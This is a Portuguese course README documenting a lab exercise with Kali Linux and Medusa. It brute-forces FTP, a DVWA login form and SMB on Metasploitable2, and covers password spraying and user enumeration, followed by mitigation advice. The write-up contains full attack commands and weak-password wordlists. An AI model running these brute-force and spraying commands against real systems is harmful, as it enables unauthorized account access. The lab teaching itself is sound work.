# Ataques de Força Bruta com Kali Linux e Medusa

**Projeto prático de auditoria de segurança ofensiva em ambiente controlado** Disciplina/Trilha: Segurança Ofensiva — Digital Innovation One (DIO)

## Objetivo

Este repositório documenta a execução de ataques de força bruta simulados contra ambientes propositalmente vulneráveis (Metasploitable2 e DVWA), utilizando a ferramenta Medusa a partir do Kali Linux, em uma rede isolada (host-only). O objetivo é compreender na prática como esses ataques funcionam contra serviços FTP, aplicações web e SMB, e propor medidas de mitigação.

> ⚠️ Todos os testes foram realizados exclusivamente em um laboratório isolado, sem conexão com redes externas ou sistemas de terceiros, com fins estritamente educacionais.

## Ambiente de Laboratório

| Máquina | Sistema | Função | IP (rede host-only) |
| --- | --- | --- | --- |
| VM 1 | Kali Linux | Máquina atacante | 192.168.56.10 |
| VM 2 | Metasploitable2 | Alvo vulnerável (FTP, SMB, DVWA) | 192.168.56.20 |

### Configuração da rede (VirtualBox)

1. Criar um **Host-Only Network** no VirtualBox (`Arquivo > Configurações de Rede Hospedeiro`), ex.: `vboxnet0` com faixa `192.168.56.0/24`.
2. Configurar o adaptador de rede de **ambas** as VMs (Kali e Metasploitable2) como **Host-Only Adapter**.
3. Validar conectividade entre as VMs:

```bash
ping 192.168.56.20
```

4. Confirmar o IP do Kali:

```bash
ip a
```

### Reconhecimento inicial (Nmap)

Antes de qualquer ataque, foi feito um escaneamento de portas e serviços no alvo:

```bash
nmap -sV -p 21,80,139,445 192.168.56.20
```

Serviços identificados: FTP (21), HTTP/DVWA (80), SMB (139/445).

## Wordlists utilizadas

Para fins didáticos, foram criadas wordlists simples de usuários e senhas.

`usuarios.txt`:

```
msfadmin
admin
user
root
service
```

`senhas.txt`:

```
msfadmin
admin
password
123456
letmein
admin123
```

> Em um cenário real, wordlists maiores (como `rockyou.txt`, já incluída no Kali em `/usr/share/wordlists/`) seriam usadas. Aqui optou-se por listas reduzidas para tornar os testes rápidos e reproduzíveis.

## Cenário 1 — Força bruta em FTP

**Comando utilizado:**

```bash
medusa -h 192.168.56.20 -U usuarios.txt -P senhas.txt -M ftp
```

**Parâmetros:**

- `-h`: host alvo
- `-U` / `-P`: arquivos de usuários e senhas
- `-M ftp`: módulo FTP

**Resultado esperado:** Medusa testa combinações de usuário/senha contra o serviço FTP e reporta na tela as credenciais válidas encontradas (ex.: `msfadmin:msfadmin`), confirmadas em seguida com login manual:

```bash
ftp 192.168.56.20
```

## Cenário 2 — Automação de tentativas em formulário web (DVWA)

O DVWA foi acessado em `http://192.168.56.20/dvwa`, com nível de segurança ajustado em **DVWA Security** para `low`, e o módulo **Brute Force** utilizado como alvo.

**Comando utilizado:**

```bash
medusa -h 192.168.56.20 -U usuarios.txt -P senhas.txt -M http -m DIR:/dvwa/vulnerabilities/brute/ -m FORM:'username=^USER^&password=^PASS^&Login=Login' -T 10
```

**Parâmetros relevantes:**

- `-M http`: módulo HTTP
- `-m FORM:`: define os campos do formulário e os placeholders `^USER^` / `^PASS^`
- `-T 10`: número de threads paralelas

**Observação prática:** para que o ataque funcione, é necessário capturar previamente o cookie de sessão do DVWA (ex.: via `curl` ou proxy como Burp Suite) e incluí-lo no cabeçalho da requisição, já que o DVWA exige autenticação de sessão para acessar a página de login do módulo de força bruta.

## Cenário 3 — Password spraying em SMB com enumeração de usuários

**Enumeração prévia de usuários via SMB:**

```bash
enum4linux -U 192.168.56.20
```

ou alternativamente:

```bash
smbclient -L //192.168.56.20/ -N
```

**Password spraying com Medusa:**

```bash
medusa -h 192.168.56.20 -U usuarios_enumerados.txt -p "123456" -M smbnt
```

**Diferença do password spraying para o brute force tradicional:** em vez de testar muitas senhas contra um único usuário (o que pode causar bloqueio de conta), testa-se **uma senha comum** contra **muitos usuários** — técnica usada por atacantes reais justamente para evitar mecanismos de lockout.

## Validação dos acessos

Para cada cenário, o sucesso do ataque foi validado por login manual com as credenciais encontradas:

- **FTP:** `ftp 192.168.56.20` seguido de login com usuário/senha identificados.
- **DVWA:** login manual na interface web com as credenciais obtidas.
- **SMB:** `smbclient //192.168.56.20/share -U usuario%senha` para confirmar acesso ao compartilhamento.

## Reflexão: vulnerabilidades identificadas

- Uso de **credenciais padrão e senhas fracas** (ex.: `msfadmin:msfadmin`) em serviços expostos.
- **Ausência de limite de tentativas** (rate limiting / account lockout) no FTP e no SMB.
- Formulário de login do DVWA (nível *low*) **sem proteção contra automação** (sem CAPTCHA, sem delay, sem bloqueio por IP).
- **Enumeração de usuários possível via SMB** sem autenticação prévia, facilitando ataques de password spraying.

## Medidas de mitigação propostas

| Vulnerabilidade | Mitigação recomendada |
| --- | --- |
| Senhas fracas/padrão | Política de senhas fortes, troca de credenciais padrão, gerenciador de senhas |
| Ausência de lockout | Bloqueio de conta após N tentativas falhas (ex.: `fail2ban`, políticas de lockout no AD) |
| Força bruta em formulários web | Rate limiting, CAPTCHA, delay progressivo, WAF |
| Falta de MFA | Autenticação multifator em todos os serviços críticos |
| Enumeração de usuários via SMB | Desabilitar sessões nulas (`null sessions`), restringir SMB a redes internas, segmentação de rede |
| Falta de monitoramento | Monitoramento de logs e alertas para múltiplas tentativas de login falhas (SIEM, fail2ban, auditd) |
| Exposição desnecessária de serviços | Hardening do servidor, firewall restringindo portas (21, 139, 445) apenas a hosts autorizados |

## Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
└── images/
    ├── nmap-scan.png
    ├── medusa-ftp.png
    ├── medusa-dvwa.png
    └── medusa-smb.png
```

## Ferramentas utilizadas

- **Kali Linux** — distribuição para testes de segurança ofensiva
- **Metasploitable2** — ambiente intencionalmente vulnerável
- **DVWA (Damn Vulnerable Web Application)** — aplicação web vulnerável para testes
- **Medusa** — ferramenta de força bruta paralela
- **Nmap** — varredura de portas e serviços
- **enum4linux / smbclient** — enumeração de usuários e compartilhamentos SMB

## Aprendizados

Este laboratório demonstrou, na prática, como credenciais fracas e a ausência de controles básicos (rate limiting, MFA, lockout) tornam serviços expostos vulneráveis a ataques de força bruta e password spraying. Também evidenciou a importância da enumeração como etapa prévia de reconhecimento em um ataque real, reforçando que a defesa em profundidade (defense in depth) — combinando políticas de senha, monitoramento e segmentação de rede — é essencial para mitigar esse tipo de ameaça.

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/)
